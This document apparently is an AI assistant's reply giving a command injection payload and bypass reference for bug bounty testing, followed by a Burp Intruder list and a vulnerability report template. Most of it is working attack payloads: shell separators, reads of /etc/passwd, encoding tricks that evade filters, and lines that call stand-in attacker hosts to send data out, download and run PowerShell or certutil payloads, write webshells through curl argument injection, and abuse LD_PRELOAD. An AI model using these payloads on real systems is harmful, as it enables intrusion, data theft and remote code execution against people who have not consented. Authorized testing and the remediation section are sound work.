Here is the **Command Injection payload and bypass reference** in the same grouped plain-text format as the previous lists. Replace `TARGET`, `attacker.example`, `COLLABORATOR_DOMAIN`, and `LHOST` with your own values.

**Core rule before testing:** command injection has three distinct confirmation channels — **in-band output reflection**, **time-based delay**, and **out-of-band (OOB) callback**. Do not conclude “not vulnerable” from a missing output echo alone. A blind endpoint can still be fully exploitable. Also note that `curl` and Intruder do not prove exploitability by themselves; the payload must reach a shell context, and for blind cases you must observe the delay or callback yourself.

---

## 1. Basic Separators — Baseline Probing (Unix and Windows)

The first payloads to send to every candidate parameter. A reflected `uid=` or `root:x:0:0:` confirms in-band injection.

```text
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id
%0aid
%0a id
id
; whoami
| whoami
|| whoami
& whoami
&& whoami
`whoami`
$(whoami)
%0a whoami
```

Windows separators (cmd.exe):

```text
& whoami
| whoami
|| whoami
&& whoami
%0a whoami
```

Source: HackTricks command injection separator table (`ls||id`, `ls|id`, `ls&&id`, `ls&id`, `%0A id`); TORCH separator list (`; id`, `| id`, `|| id`, `&& id`, `` `id` ``, `$(id)`, `%0aid`, `{id,}`, `<(id)`); PortSwigger reference example (`productId=1&storeId=1|whoami`, `;id`, `` `id` ``).

---

## 2. In-Band Command Execution — Output Reflection

When the command output appears in the HTTP response. The payload just needs to chain a command whose output you can recognize.

```text
; cat /etc/passwd
| cat /etc/passwd
|| cat /etc/passwd
& cat /etc/passwd
&& cat /etc/passwd
`cat /etc/passwd`
$(cat /etc/passwd)
; ls -la
| ls -la
; uname -a
| uname -a
; echo CMDI_CANARY_7x9k2
& echo CMDI_CANARY_7x9k2
; echo CMDI_CANARY_7x9k2 ;
| echo CMDI_CANARY_7x9k2
```

Windows in-band:

```text
& type C:\windows\win.ini
| type C:\windows\win.ini
& dir
| dir
& ver
| systeminfo
```

Source: PortSwigger canary detection (`& echo CMDI_CANARY_7x9k2 &`, `| echo ...`, `; echo ...`); PortSwigger reference command table.

---

## 3. Time-Based Detection — Blind Command Injection (Linux)

When no output is returned. A consistent ~5–10 second delay confirms execution.

```text
; sleep 10
| sleep 10
|| sleep 10
& sleep 10
&& sleep 10
`sleep 10`
$(sleep 10)
; ping -c 10 127.0.0.1
|| ping -c 10 127.0.0.1
& ping -c 10 127.0.0.1
; sleep 5;
%0a sleep 10
%0asleep 10
email=test@example.com||ping+-c+10+127.0.0.1||
email=test@example.com;sleep+10;
email=test@example.com%0asleep+10
email=test@example.com`sleep 10`
```

Source: PortSwigger time-based section (`& ping -c 10 127.0.0.1 &`, `|| ping -c 10 127.0.0.1 ||`, `; sleep 10`, `` `sleep 10` ``, `$(sleep 10)`); payloadplayground blind time-based list (`; sleep 5`, `| sleep 5`, `& sleep 5`, `` `sleep 5` ``, `$(sleep 5)`).

---

## 4. Time-Based Detection — Windows

```text
& ping -n 10 127.0.0.1
|| ping -n 10 127.0.0.1
| ping -n 10 127.0.0.1
& timeout /t 10
& timeout /T 5 /NOBREAK
& ping -n 6 127.0.0.1
& waitfor /T 5 signal777
```

Source: PortSwigger Windows time-based (`& ping -n 10 127.0.0.1 &`, `|| ping -n 10 127.0.0.1 ||`, `| ping -n 10 127.0.0.1`); payloadplayground Windows blind list (`& ping -n 6 127.0.0.1 &`, `| ping -n 6 127.0.0.1 &`, `& timeout /t 5 &`); cybermes skill (`& timeout /T 5 /NOBREAK &`, `& waitfor /T 5 signal777`).

---

## 5. Out-of-Band (OOB) Detection — DNS Callback

Use when the response neither reflects output nor delays visibly. A DNS lookup to your listener confirms execution unambiguously.

**Linux DNS:**

```text
; nslookup attacker.example
| nslookup attacker.example
|| nslookup attacker.example
& nslookup attacker.example
`nslookup attacker.example`
$(nslookup attacker.example)
; dig attacker.example
; host attacker.example
`nslookup attacker.example`
$(dig attacker.example)
$(nslookup attacker.example)
; nslookup $(whoami).COLLABORATOR_DOMAIN
; dig $(hostname).COLLABORATOR_DOMAIN
```

**Windows DNS:**

```text
& nslookup attacker.example
& nslookup %USERNAME%.COLLABORATOR_DOMAIN
& nslookup $RANDOM.your.oast
```

**CDN/WAF note (Cloudflare and similar):** stock `nslookup <x>`, `curl <x>`, and `wget <x>` probes are often blocked at the edge. Use `host <x>`, `dig <x>`, or `ping -c1 <x>` instead, and avoid `oastify.com`/`interact.sh`/`burpcollaborator.net` domains — switch to `oast.fun`, `oast.me`, `oast.pro`, `oast.site`, `canarytokens.com`, `requestrepo.com`, or your own domain. A clean run is **not** evidence of absence if the edge blocked the payload.

Source: HackTricks OOB DNS examples (`& nslookup attacker.com`, `|| nslookup attacker.com ||`, `` `nslookup attacker.com` ``, `$(nslookup attacker.com)`); payloadplayground DNS detection (`; nslookup attacker.com`, `; dig attacker.com`, `; host attacker.com`, `` `nslookup attacker.com` ``, `$(dig attacker.com)`, `; nslookup $(whoami).attacker.com`); TORCH CDN/WAF axis table; Agentic-Bug-Hunter Windows OAST (`nslookup $RANDOM.your.oast`).

---

## 6. Out-of-Band (OOB) Detection — HTTP Callback

**Linux HTTP:**

```text
; curl http://COLLABORATOR_DOMAIN/cmdi-confirm
& curl http://COLLABORATOR_DOMAIN/cmdi-confirm
& wget http://COLLABORATOR_DOMAIN/cmdi-confirm
; curl http://attacker.example/$(whoami)
; wget http://attacker.example/$(cat /etc/hostname)
$(curl http://attacker.example/?data=$(id|base64))
; curl http://<id>.oob.example/`whoami`
$(curl http://<id>.oob.example)
```

**Windows HTTP:**

```text
& certutil -urlcache -split -f http://attacker.example/%USERNAME%
& powershell -c "Invoke-WebRequest http://attacker.example/$env:USERNAME"
& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.example/shell.ps1')"
& certutil -urlcache -split -f http://$RANDOM.your.oast/x x
```

Source: PortSwigger HTTP callback (`& curl http://attacker.com/cmdi-confirm`, `& wget http://attacker.com/cmdi-confirm`); payloadplayground HTTP OOB (`; curl http://attacker.com/$(whoami)`, `; wget http://attacker.com/$(cat /etc/hostname)`, `$(curl http://attacker.com/?data=$(id|base64))`); TORCH OOB confirm (`; curl http://<id>.oob.example/`whoami``, `$(curl http://<id>.oob.example)`); Agentic-Bug-Hunter Windows OAST (`&powershell -c "(New-Object Net.WebClient).DownloadString('http://$RANDOM.your.oast')"`, `&certutil -urlcache -split -f http://$RANDOM.your.oast/x x`).

---

## 7. File-Based Output (Blind)

Write command output to a web-accessible file, then fetch it. This is the fastest way to get full output once a blind injection is confirmed.

**Linux:**

```text
; id > /var/www/html/output.txt
; whoami > /var/www/html/output.txt
| id > /var/www/html/output.txt
; id > /tmp/out.txt
; cat /etc/passwd > /var/www/html/passwd.txt
```

Then access `http://TARGET/output.txt`.

**Windows:**

```text
& whoami > C:\inetpub\wwwroot\output.txt
& dir > C:\inetpub\wwwroot\dir.txt
```

Source: payloadplayground file-based detection (`; id > /var/www/html/output.txt`, `; whoami > /var/www/html/output.txt`); HackTricks file write example (`vuln=echo PAYLOAD > /tmp/pay.txt; cat /tmp/pay.txt | base64 -d > /tmp/pay; chmod 744 /tmp/pay; /tmp/pay`).

---

## 8. Space and Separator Bypass (Linux)

When spaces are filtered. `${IFS}` is the most common alternative, but it does not work inside `$()` subshells — use a literal space or tab there if allowed.

```text
cat${IFS}/etc/passwd
cat$IFS/etc/passwd
cat$IFS$9/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
X=$'cat\x20/etc/passwd'&&$X
ls${IFS}-la
127.0.0.1%0a${IFS}
127.0.0.1%0a%09{ls,-la}
127.0.0.1%0abash%09-c%09"id"%0a
```

Windows space bypass:

```text
type%PROGRAMFILES:~10,1%file.txt
cmd/c"whoami"
```

Source: payloadplayground space bypass (`cat${IFS}/etc/passwd`, `cat$IFS/etc/passwd`, `{cat,/etc/passwd}`, `cat</etc/passwd`, `X=$'cat\x20/etc/passwd'&&$X`); HackTricks `ls${LS_COLORS:10:1}${IFS}id`; TORCH space/filter bypass (`cat${IFS}/etc/passwd`, `cat$IFS$9/etc/passwd`, `{cat,/etc/passwd}`, `cat</etc/passwd`, `X=$'cat\x20/etc/passwd'&&$X`); HackTricks newline + tab (`ls%0abash%09-c%09"id"%0a`); HTB note `${IFS}` cannot be used in sub-shells (`$()`).

---

## 9. Keyword and Command Name Bypass

When `cat`, `whoami`, or `id` are blacklisted as strings.

**String concatenation / quote insertion:**

```text
c'a't /etc/passwd
c"a"t /etc/passwd
c\at /etc/passwd
c''at /et''c/pas''swd
c\at /et\c/pas\swd
who$@ami
w$()hoami
w$(x)hoami
```

**Base64 / hex / reverse:**

```text
echo d2hvYW1p | base64 -d | bash
echo${IFS}aWQK|base64${IFS}-d|sh
echo -e '\x77\x68\x6f\x61\x6d\x69' | bash
echo 'dmaohw' | rev
$(rev<<<'di')
$(printf '\151\144')
```

**Blacklist command alternatives:**

```text
tac /etc/passwd
nl /etc/passwd
head /etc/passwd
tail /etc/passwd
less /etc/passwd
more /etc/passwd
sort /etc/passwd
rev /etc/passwd | rev
xxd /etc/passwd
```

Source: payloadplayground keyword bypass (`c'a't`, `c"a"t`, `c\at`, `w$()hoami`, `w$(x)hoami`, `who$@ami`, `echo 'dmaohw' | rev`, `echo d2hvYW1p | base64 -d | bash`, `echo -e '\x77\x68\x6f\x61\x6d\x69' | bash`); TORCH char/keyword bypass (`c''at`, `c\at`, `/???/??t`, `w'h'o'a'm'i`, `$(printf '\151\144')`, `$(rev<<<'di')`, `a=c;b=at;$a$b /etc/passwd`); payloadplayground blacklist alternatives (`tac`, `nl`, `head`, `tail`, `less`, `more`, `sort`, `rev`, `xxd`).

---

## 10. Slash and Path Bypass

```text
cat ${HOME:0:1}etc${HOME:0:1}passwd
cat ${PATH:0:1}etc${PATH:0:1}passwd
cat /e?c/p?ss??
cat /e*c/p*d
cat /???/??t /???/p??s??
$(echo L2V0Yy9wYXNzd2Q= | base64 -d)
```

Source: payloadplayground slash bypass (`cat ${HOME:0:1}etc${HOME:0:1}passwd`, `cat $(echo L2V0Yy9wYXNzd2Q= | base64 -d)`, `cat /e?c/p?ss??`, `cat /e*c/p*d`); TORCH globbing (`/???/??t /???/p??s??`); WSTG environment variable bypass (`IFS`, `PATH`, `LS_COLORS`).

---

## 11. Newline Injection in Validated Host / IP Fields

A “host health check / ping / traceroute” feature often validates input as a hostname against `^[A-Za-z0-9.-]+$` per line. A literal newline (`%0a`) bypasses an `^`-anchored check and starts a new command.

```text
127.0.0.1%0aid
127.0.0.1%0awhoami
127.0.0.1%0aX
```

If `$`, `{`, `}`, `;`, `|`, `&`, `(`, `)` are blocked but space/slash/colon pass, fetch a script and execute it:

```text
127.0.0.1 curl http://LHOST:8000/s -o /tmp/s bash /tmp/s
```

Source: TORCH validated host/IP field section (`127.0.0.1%0aid`, per-line regex bypass, `${IFS}` dead but literal space allowed).

---

## 12. Allowlist and Prefix-Match Bypass

When the app permits only one fixed command but checks it weakly (`startswith`, `strpos === 0`, prefix `in_array`), chain your command off the allowed prefix.

```text
date;id
date && id
date | id
date `id`
date $(id)
ping -c1 127.0.0.1;cat /flag
```

Source: TORCH allowlist/prefix-match bypass (`date;id`, `date && id`, `date | id`, `date `id``, `date $(id)`, `ping -c1 127.0.0.1;cat /flag`).

---

## 13. Argument Injection — Curl, Wget, ffmpeg, ImageMagick

Not shell metacharacter injection, but **option injection**: user input starting with `-` is interpreted as a command-line flag. A critical HackerOne report on curl short-flag grouping shows `curl -os /etc/passwd --url http://attacker.example` turns a downloader into a file overwriter.

**Curl:**

```text
-os /var/www/html/shell.php --url http://attacker.example
-oRCE.txt http://a
--upload-file /etc/passwd ftp://COLLABORATOR_DOMAIN
-F @/etc/passwd http://COLLABORATOR_DOMAIN
-K /dev/stdin
```

**Wget:**

```text
--use-askpass=/tmp/x
```

**ffmpeg:**

```text
-i concat:'|id'
```

**ImageMagick convert:**

```text
TEXT:'|id'
```

Source: HackerOne curl short-flag grouping report (`-os /etc/passwd --url http://attacker.com`, `-o` consumes next argument); H-mmer argument injection reference (`-oRCE.txt http://a`, `--upload-file /etc/passwd ftp://OAST`, `-F @/etc/passwd http://OAST`, `-K /dev/stdin`, `--use-askpass=/tmp/x`, `-i concat:'|id'`, `TEXT:'|id'`).

---

## 14. Windows-Specific Payloads

**CMD chaining:**

```text
& whoami
| whoami
|| whoami
&& whoami
%0a whoami
```

**PowerShell encoded:**

```text
& powershell -enc <BASE64_ENCODED_COMMAND>
& powershell -c "IEX(New-Object Net.WebClient).DownloadString('http://attacker.example/shell.ps1')"
```

**CMD variable tricks:**

```text
set x=who&&set y=ami&&%x%%y%
cmd /V:ON /C "set cmd=whoami&&!cmd!"
%COMSPEC:~-7,1%
```

**OOB and file write:**

```text
& certutil -urlcache -split -f http://attacker.example/file.exe payload.exe
& nslookup %USERNAME%.COLLABORATOR_DOMAIN
& whoami > C:\inetpub\wwwroot\output.txt
```

Source: payloadplayground Windows payloads (`%COMSPEC:~-7,1%`, `powershell -enc`, `set x=who&&set y=ami&&%x%%y%`, `cmd /V:ON /C "set cmd=whoami&&!cmd!"`); TORCH Windows section (`& whoami`, `| whoami`, `&& whoami`, `%0a whoami`, `& powershell -enc <b64>`, `& nslookup <id>.oob.example`); Agentic-Bug-Hunter Windows OAST (`certutil`, `powershell`); portswigger Windows time-based.

---

## 15. Real Bug Bounty and CVE-Derived Payloads

**Curl short-flag grouping (HackerOne #3669305, Critical):**

```text
-os /var/www/html/shell.php --url http://attacker.example
```

Source: argument injection root cause and PoC.

**IBM Portal middleware auth bypass (HackerOne #3088290, Critical, CVE-2025-29927):**

```text
x-middleware-subrequest: middleware:middleware:middleware:middleware:middleware
```

This is a middleware bypass that enables command injection in Next.js-based portals. Source: HackerOne report summary.

**MTN / Skype for Business CVE-2023-41763 chain (HackerOne #2309291):**

```text
lwa/Webpages/LwaClient.aspx?meeturl=...template-injection...
```

Source: HackerOne report steps.

**Curl Gopher protocol CRLF command injection:**

```text
gopher://TARGET/_%0d%0aINJECTED_COMMAND
```

Source: HackerOne curl Gopher report (`%0d%0a` in the Gopher path smuggles additional commands).

**Docker/container escape via `LD_PRELOAD` and wildcard tar:**

```text
tar cf x * -> --checkpoint-action=exec
LD_PRELOAD=/tmp/evil.so
```

Source: TORCH argument/PATH injection (`file -- -oG /tmp/x`, `LD_PRELOAD`, wildcard `tar cf x * -> --checkpoint-action=exec`).

---

## 16. Burp Intruder Payload List — Direct Load

Load these lines into Intruder’s Simple list, targeting candidate parameters (`cmd=`, `exec=`, `ping=`, `host=`, `ip=`, `email=`, `url=`, `filename=`). Use `Grep - Match` rules: `uid=`, `root:x:0:0:`, `CMDI_CANARY`, `Directory of`, `Volume Serial Number`.

```text
; id
| id
|| id
& id
&& id
`id`
$(id)
%0a id
%0aid
; whoami
| whoami
|| whoami
& whoami
&& whoami
`whoami`
$(whoami)
%0a whoami
; cat /etc/passwd
| cat /etc/passwd
$(cat /etc/passwd)
`cat /etc/passwd`
; sleep 10
| sleep 10
& sleep 10
`sleep 10`
$(sleep 10)
; ping -c 10 127.0.0.1
|| ping -c 10 127.0.0.1
& ping -n 10 127.0.0.1
& timeout /T 5 /NOBREAK
; nslookup attacker.example
$(nslookup attacker.example)
& nslookup attacker.example
; curl http://COLLABORATOR_DOMAIN/cmdi
& wget http://COLLABORATOR_DOMAIN/cmdi
cat${IFS}/etc/passwd
{cat,/etc/passwd}
cat</etc/passwd
c'a't /etc/passwd
w$()hoami
echo d2hvYW1p | base64 -d | bash
$(rev<<<'di')
${HOME:0:1}etc${HOME:0:1}passwd
/e?c/p?ss??
127.0.0.1%0aid
date;id
date && id
-os /var/www/html/shell.php --url http://attacker.example
--use-askpass=/tmp/x
-i concat:'|id'
TEXT:'|id'
& powershell -enc <BASE64>
& certutil -urlcache -split -f http://COLLABORATOR_DOMAIN/x x
```

**Intruder strategy:** start with `; id`, `| id`, `& id`, `` `id` ``, `$(id)`, and `%0a id` on every parameter. If any produces `uid=`, you have in-band injection and can stop. If all return identical responses, switch to the time-based set (`sleep 10`, `ping -c 10`, `timeout /T 5`) and measure response delta. If timing is inconclusive, switch to OOB (`nslookup`, `curl`, `wget`) with a fresh listener. Do not cycle through the entire list blindly — each stage rules out a different confirmation channel.

---

## 17. Final Report Template

**Title**
OS Command Injection in `[parameter]` at `[endpoint]` leading to remote code execution

**Severity**
`[Critical]` — arbitrary OS command execution is generally Critical.

**Summary**
The application passes user-controlled input from `[parameter]` to a system shell without sanitization or argument separation. An attacker can append OS commands that execute with the privileges of the web application process.

**Affected Asset**
- URL: `https://[target]/[path]?[parameter]=[value]`
- Parameter: `[parameter]`
- Context: `[In-band output / Time-based blind / OOB blind]`
- Confirmation channel used: `[response reflection / delay / DNS or HTTP callback]`

**Steps to Reproduce**
1. Inject the baseline separator payload: `[; id / | id / $(id) / %0a id]`
2. If output is reflected, confirm with `[cat /etc/passwd or whoami]`.
3. If no output, confirm with time-based: `[; sleep 10]` and observe a ~10s delay.
4. If timing is inconclusive, confirm with OOB: `[; nslookup <id>.COLLABORATOR_DOMAIN]` and check the listener log.
5. Escalate to `id`, `uname -a`, `hostname`, and file read to demonstrate impact.

**Impact**
- Arbitrary command execution as the web server user.
- Read application source, configuration, credentials, and cloud metadata.
- Write webshell or cron entry for persistence.
- Pivot to internal network services.

**Remediation**
- Do not pass user input to shell strings. Use language-native APIs or argument arrays (`subprocess.run([...], shell=False)`).
- If a CLI must be invoked, use an allowlist of permitted commands and validate arguments as discrete values.
- Reject input starting with `-` on CLI wrappers to prevent argument injection.
- Run the web process with least privilege; use containers/seccomp to limit post-exploitation.
- Do not rely on blocklists of `;`, `|`, `$`, or spaces — `${IFS}`, newlines, and encoding bypass them.

**References**
- PortSwigger Web Security Academy: OS Command Injection labs.
- HackTricks: Command Injection.
- PayloadsAllTheThings: Command Injection.
- HackerOne #3669305 (curl short-flag argument injection), #3088290 (IBM Portal), #2309291 (MTN/Skype chain).
- OWASP WSTG: Command Injection filter evasion.

---

**Sources used for this reference**
PortSwigger OS Command Injection reference (separators, canary, time-based, OOB, Windows payloads); HackTricks Command Injection (separator table, newline/tab, filter bypass, parameters, time/DNS exfiltration); payloadplayground Command Injection Cheat Sheet (operators, blind time-based, DNS/HTTP OOB, file-based, space/keyword/slash bypass, Windows payloads); TORCH OS Command Injection payloads (separators, OOB, CDN/WAF axes, validated host fields, allowlist bypass, Windows, argument injection); HackerOne disclosed reports (#3669305 curl argument injection, #3088290 IBM Portal, #2309291 MTN); Agentic-Bug-Hunter Windows OAST payloads; OWASP WSTG filter evasion (`IFS`, `PATH`, `LS_COLORS`).
